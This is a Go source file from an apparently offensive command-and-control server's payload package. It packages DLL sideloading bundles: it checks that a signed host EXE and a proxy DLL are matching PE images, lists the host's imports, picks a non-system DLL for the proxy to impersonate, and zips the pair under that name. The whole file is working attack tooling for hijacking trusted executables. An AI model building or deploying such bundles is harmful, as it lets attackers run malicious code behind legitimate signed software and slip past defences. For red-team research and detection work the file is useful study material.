package payload

// Sideload packaging (P4 parity, §6.4): an operator supplies an already-signed
// host EXE and a compiled proxy DLL. The server validates the PE pair (same
// machine type, host is an EXE, DLL is a DLL), lists the host's imported DLL
// names so the operator can pick which one the proxy masquerades as, and builds
// a zip bundle named "<imported-dll-name>" for the proxy. The server never
// re-signs the host and never bundles a signed third-party host.

import (
	"archive/zip"
	"bytes"
	"debug/pe"
	"encoding/binary"
	"fmt"
	"path"
	"sort"
	"strings"
)

// SideloadInfo is the validated metadata returned with a built bundle.
type SideloadInfo struct {
	HostArch     string   `json:"host_arch"`
	ProxyArch    string   `json:"proxy_arch"`
	HostImports  []string `json:"host_imports"`
	SuggestedDLL string   `json:"suggested_dll"`
	BundleName   string   `json:"bundle_name"`
	DLLName      string   `json:"dll_name"`
	HostName     string   `json:"host_name"`
	HostSize     int      `json:"host_size"`
	ProxySize    int      `json:"proxy_size"`
}

// peMachineToArch maps COFF machine values to the arch name the console uses.
func peMachineToArch(machine uint16) (string, bool) {
	switch machine {
	case 0x8664:
		return "amd64", true
	case 0x14c:
		return "386", true
	case 0xaa64:
		return "arm64", true
	default:
		return "", false
	}
}

// inspectPEFile parses one PE image from bytes and returns machine/arch plus
// whether it is a DLL, without touching the disk.
func inspectPEFile(data []byte) (machine uint16, arch string, isDLL bool, err error) {
	if len(data) < 64 || data[0] != 'M' || data[1] != 'Z' {
		return 0, "", false, fmt.Errorf("not a PE image (missing MZ header)")
	}
	f, perr := pe.NewFile(bytes.NewReader(data))
	if perr != nil {
		return 0, "", false, fmt.Errorf("not a valid PE image: %v", perr)
	}
	defer f.Close()
	arch, ok := peMachineToArch(f.Machine)
	if !ok {
		return 0, "", false, fmt.Errorf("unsupported PE machine 0x%04x", f.Machine)
	}
	if f.Characteristics&pe.IMAGE_FILE_EXECUTABLE_IMAGE == 0 {
		return 0, "", false, fmt.Errorf("PE is missing IMAGE_FILE_EXECUTABLE_IMAGE")
	}
	return f.Machine, arch, f.Characteristics&pe.IMAGE_FILE_DLL != 0, nil
}

// peImportLibraries returns the DLL names the image imports. It uses the
// debug/pe ImportedLibraries helper (Go 1.22+) and falls back to scanning the
// raw image for import-descriptor DLL name strings when the helper yields
// nothing (Go-built PE images often expose an empty table to debug/pe).
func peImportLibraries(data []byte) []string {
	f, err := pe.NewFile(bytes.NewReader(data))
	if err != nil {
		return nil
	}
	defer f.Close()
	seen := map[string]bool{}
	var out []string
	add := func(name string) {
		name = strings.TrimSpace(strings.ToLower(name))
		if name == "" || seen[name] {
			return
		}
		seen[name] = true
		out = append(out, name)
	}
	if libs, lerr := f.ImportedLibraries(); lerr == nil {
		for _, l := range libs {
			add(l)
		}
	}
	if len(out) == 0 {
		// debug/pe's ImportedSymbols returns "function:library.dll" entries;
		// import libraries returned nothing for some Go-built images.
		if syms, serr := f.ImportedSymbols(); serr == nil {
			for _, s := range syms {
				if i := strings.LastIndexByte(s, ':'); i > 0 && i+1 < len(s) {
					add(s[i+1:])
				}
			}
		}
	}
	if len(out) == 0 {
		// Raw fallback: locate the import directory and read each descriptor's
		// Name RVA (a NUL-terminated ASCII DLL name in the image). Bounded to
		// 64 descriptors and 128 bytes per name.
		dd := peDataDirectory(f, 1)
		if dd != nil && dd.VirtualAddress != 0 {
			tableOff := peRVAToFileOffset(f, dd.VirtualAddress)
			if tableOff >= 0 {
				for i := 0; i < 64; i++ {
					off := tableOff + i*20
					if off+20 > len(data) {
						break
					}
					nameRVA := binary.LittleEndian.Uint32(data[off+12 : off+16])
					if nameRVA == 0 {
						break
					}
					fileOff := peRVAToFileOffset(f, nameRVA)
					if fileOff < 0 || fileOff >= len(data) {
						continue
					}
					end := fileOff
					for end < len(data) && end-fileOff < 128 && data[end] != 0 {
						end++
					}
					if end > fileOff {
						name := string(data[fileOff:end])
						if strings.HasSuffix(strings.ToLower(name), ".dll") {
							add(name)
						}
					}
				}
			}
		}
	}
	sort.Strings(out)
	return out
}

// peRVAToFileOffset converts an RVA to a file offset using the section table.
func peRVAToFileOffset(f *pe.File, rva uint32) int {
	for _, s := range f.Sections {
		if rva >= s.VirtualAddress && rva < s.VirtualAddress+max(s.VirtualSize, s.Size) {
			return int(s.Offset) + int(rva-s.VirtualAddress)
		}
	}
	return -1
}

// isSideloadableImport reports whether an imported DLL name is a plausible
// proxy target: a plain .dll (not an API-set / KnownDLL / core system stub).
func isSideloadableImport(name string) bool {
	n := strings.ToLower(strings.TrimSpace(name))
	if !strings.HasSuffix(n, ".dll") || strings.HasPrefix(n, "api-ms-win-") || strings.HasPrefix(n, "ext-ms-win-") {
		return false
	}
	switch n {
	case "kernel32.dll", "ntdll.dll", "user32.dll", "gdi32.dll", "advapi32.dll", "shell32.dll",
		"ole32.dll", "oleaut32.dll", "ws2_32.dll", "rpcrt4.dll", "crypt32.dll", "bcrypt.dll":
		return false
	}
	return true
}

// SuggestedProxyDLL picks the first host import that is a plausible proxy
// target. ok=false when the host imports only API-set/core system libraries.
func SuggestedProxyDLL(hostImports []string) (string, bool) {
	for _, imp := range hostImports {
		if isSideloadableImport(imp) {
			return imp, true
		}
	}
	return "", false
}

// sanitizeBundleName reduces an operator-supplied file name to a safe base.
func sanitizeBundleName(name, fallback string) string {
	base := strings.TrimSpace(name)
	if base == "" {
		return fallback
	}
	base = strings.ReplaceAll(base, "\\", "/")
	base = path.Base(base)
	base = strings.Map(func(r rune) rune {
		if r < 0x20 || r == 0x7f || strings.ContainsRune(`<>:"|?*`, r) {
			return -1
		}
		return r
	}, base)
	if base == "" || base == "." || base == ".." {
		return fallback
	}
	if len(base) > 120 {
		base = base[:120]
	}
	return base
}

// ValidateSideloadPair checks a host EXE + proxy DLL pair and returns the
// metadata used by the bundle builder. Both must be the same machine type, the
// host must not be a DLL and the proxy must be a DLL.
func ValidateSideloadPair(hostEXE, proxyDLL []byte, hostName, dllName string) (SideloadInfo, error) {
	var info SideloadInfo
	if len(hostEXE) == 0 {
		return info, fmt.Errorf("host EXE is required")
	}
	if len(proxyDLL) == 0 {
		return info, fmt.Errorf("proxy DLL is required")
	}
	hm, harch, hisDLL, herr := inspectPEFile(hostEXE)
	if herr != nil {
		return info, fmt.Errorf("host EXE: %v", herr)
	}
	if hisDLL {
		return info, fmt.Errorf("host must be an executable image, not a DLL")
	}
	pm, parch, pisDLL, perr := inspectPEFile(proxyDLL)
	if perr != nil {
		return info, fmt.Errorf("proxy DLL: %v", perr)
	}
	if !pisDLL {
		return info, fmt.Errorf("proxy must be a DLL image (IMAGE_FILE_DLL not set)")
	}
	if hm != pm {
		return info, fmt.Errorf("host is %s (0x%04x) but proxy DLL is %s (0x%04x); architectures must match", harch, hm, parch, pm)
	}
	imports := peImportLibraries(hostEXE)
	suggested, _ := SuggestedProxyDLL(imports)
	dllName = strings.TrimSpace(dllName)
	if dllName == "" {
		if suggested == "" {
			return info, fmt.Errorf("host imports no plain DLL that could be proxied automatically; name the DLL explicitly (dll_name). host imports: %s", strings.Join(imports, ", "))
		}
		dllName = suggested
	}
	dllName = path.Base(strings.ReplaceAll(dllName, "\\", "/"))
	if !strings.HasSuffix(strings.ToLower(dllName), ".dll") || strings.ContainsAny(dllName, `/\:*?"<>|`) || dllName == ".dll" {
		return info, fmt.Errorf("dll_name must be a plain .dll file name")
	}
	hostName = sanitizeBundleName(hostName, "host.exe")
	if !strings.HasSuffix(strings.ToLower(hostName), ".exe") {
		hostName += ".exe"
	}
	info = SideloadInfo{
		HostArch: harch, ProxyArch: parch, HostImports: imports,
		SuggestedDLL: suggested, DLLName: dllName, HostName: hostName,
		HostSize: len(hostEXE), ProxySize: len(proxyDLL),
		BundleName: strings.TrimSuffix(hostName, ".exe") + "-sideload.zip",
	}
	return info, nil
}

// BuildSideloadBundle builds the zip containing the host EXE and the proxy DLL
// named as the import the host will load. No re-signing, no third-party bytes.
func BuildSideloadBundle(hostEXE, proxyDLL []byte, hostName, dllName string) ([]byte, SideloadInfo, error) {
	info, err := ValidateSideloadPair(hostEXE, proxyDLL, hostName, dllName)
	if err != nil {
		return nil, info, err
	}
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	add := func(name string, data []byte) error {
		w, werr := zw.Create(name)
		if werr != nil {
			return werr
		}
		_, werr = w.Write(data)
		return werr
	}
	if err := add(info.HostName, hostEXE); err != nil {
		return nil, info, err
	}
	if err := add(info.DLLName, proxyDLL); err != nil {
		return nil, info, err
	}
	if err := zw.Close(); err != nil {
		return nil, info, err
	}
	return buf.Bytes(), info, nil
}

// PEVersionInfo extracts VS_FIXEDFILEINFO FileVersion from a PE resource when
// present; it returns ok=false when the image carries none.
func PEVersionInfo(data []byte) (version string, ok bool) {
	f, err := pe.NewFile(bytes.NewReader(data))
	if err != nil {
		return "", false
	}
	defer f.Close()
	const resDirIndex = 2
	dd := peDataDirectory(f, resDirIndex)
	if dd == nil || dd.VirtualAddress == 0 {
		return "", false
	}
	// A complete VS_VERSIONINFO walk is resource-script territory; this helper
	// only reads the 52-byte VS_FIXEDFILEINFO signature when it appears in the
	// resource section's raw bytes.
	sec := peSectionContaining(f, dd.VirtualAddress)
	if sec == nil {
		return "", false
	}
	raw, rerr := sec.Data()
	if rerr != nil {
		return "", false
	}
	idx := bytes.Index(raw, []byte{0xBD, 0x04, 0xEF, 0xFE})
	if idx < 0 || idx+16+8 > len(raw) {
		return "", false
	}
	ms, ls := binary.LittleEndian.Uint32(raw[idx+8:idx+12]), binary.LittleEndian.Uint32(raw[idx+12:idx+16])
	return fmt.Sprintf("%d.%d.%d.%d", ms>>16, ms&0xffff, ls>>16, ls&0xffff), true
}

func peDataDirectory(f *pe.File, index int) *pe.DataDirectory {
	switch oh := f.OptionalHeader.(type) {
	case *pe.OptionalHeader32:
		if index < len(oh.DataDirectory) {
			return &oh.DataDirectory[index]
		}
	case *pe.OptionalHeader64:
		if index < len(oh.DataDirectory) {
			return &oh.DataDirectory[index]
		}
	}
	return nil
}

func peSectionContaining(f *pe.File, rva uint32) *pe.Section {
	for _, s := range f.Sections {
		end := s.VirtualAddress + max(s.VirtualSize, s.Size)
		if rva >= s.VirtualAddress && rva < end {
			return s
		}
	}
	return nil
}
